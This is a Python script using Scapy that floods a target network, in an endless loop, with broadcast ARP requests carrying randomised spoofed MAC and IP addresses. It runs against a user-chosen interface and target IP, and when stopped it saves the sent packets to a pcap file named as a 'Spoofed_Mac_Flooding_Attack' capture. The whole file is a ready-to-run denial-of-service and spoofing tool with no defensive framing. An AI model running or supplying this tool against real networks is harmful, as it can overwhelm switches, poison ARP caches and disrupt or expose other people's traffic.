from scapy.all import *
import random
from datetime import datetime
import argparse

def generate_random_mac():
    """Generate a random MAC address."""
    return "02:00:00:%02x:%02x:%02x" % (
        random.randint(0, 255),
        random.randint(0, 255),
        random.randint(0, 255),
    )

def generate_random_ip(base_ip):
    """Generate a random IP address with fixed first three octets and random last octet."""
    base_octets = base_ip.split('.')[:3]  # Get the first three octets
    last_octet = random.randint(1, 254)   # Generate a random last octet
    return '.'.join(base_octets + [str(last_octet)])

def flood_network(interface, target_ip):
    """Flood the network with spoofed IP and MAC addresses."""
    try:
        packets = []
        while True:
            # Generate random MAC address
            src_mac = generate_random_mac()
            
            # Generate random IP address based on user's input (target IP)
            src_ip = generate_random_ip(target_ip)
            
            # Create a spoofed ARP request packet
            arp_request = ARP(op=1, pdst=target_ip, hwdst="ff:ff:ff:ff:ff:ff", psrc=src_ip, hwsrc=src_mac)
            # Create a broadcast Ethernet frame
            ethernet_frame = Ether(dst="ff:ff:ff:ff:ff:ff", src=src_mac)
            packet = ethernet_frame / arp_request
            
            # Add packet to list
            packets.append(packet)
            
            # Send the packet
            sendp(packet, iface=interface, verbose=0)
            
            print(f"Sent packet: {src_mac} ({src_ip}) -> {target_ip}")
    except KeyboardInterrupt:
        print("\nFlooding stopped by user.")
        if packets:
            # Get the current date and time for the filename
            now = datetime.now()
            timestamp = now.strftime("%d_%b_%Y-%H_%M_%S")
            output_file = f"output/Spoofed_Mac_Flooding_Attack_{timestamp}.cap"
            # Save the packets to a pcap file
            wrpcap(output_file, packets)
            # Print the message with the actual output filename
            print(f"Refer {output_file} for detail analysis")
        sys.exit(0)
    except Exception as e:
        print(f"An error occurred: {e}")
        sys.exit(1)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Flood network with spoofed MAC and IP addresses")
    parser.add_argument("interface", type=str, help="Network interface to use (e.g., wlan0)")
    parser.add_argument("target_ip", type=str, help="Target IP address")

    args = parser.parse_args()

    print(f"Starting network flood on {args.target_ip} via {args.interface}: Refer the output file for detail analysis")    
    # Start the flood network function
    flood_network(args.interface, args.target_ip)
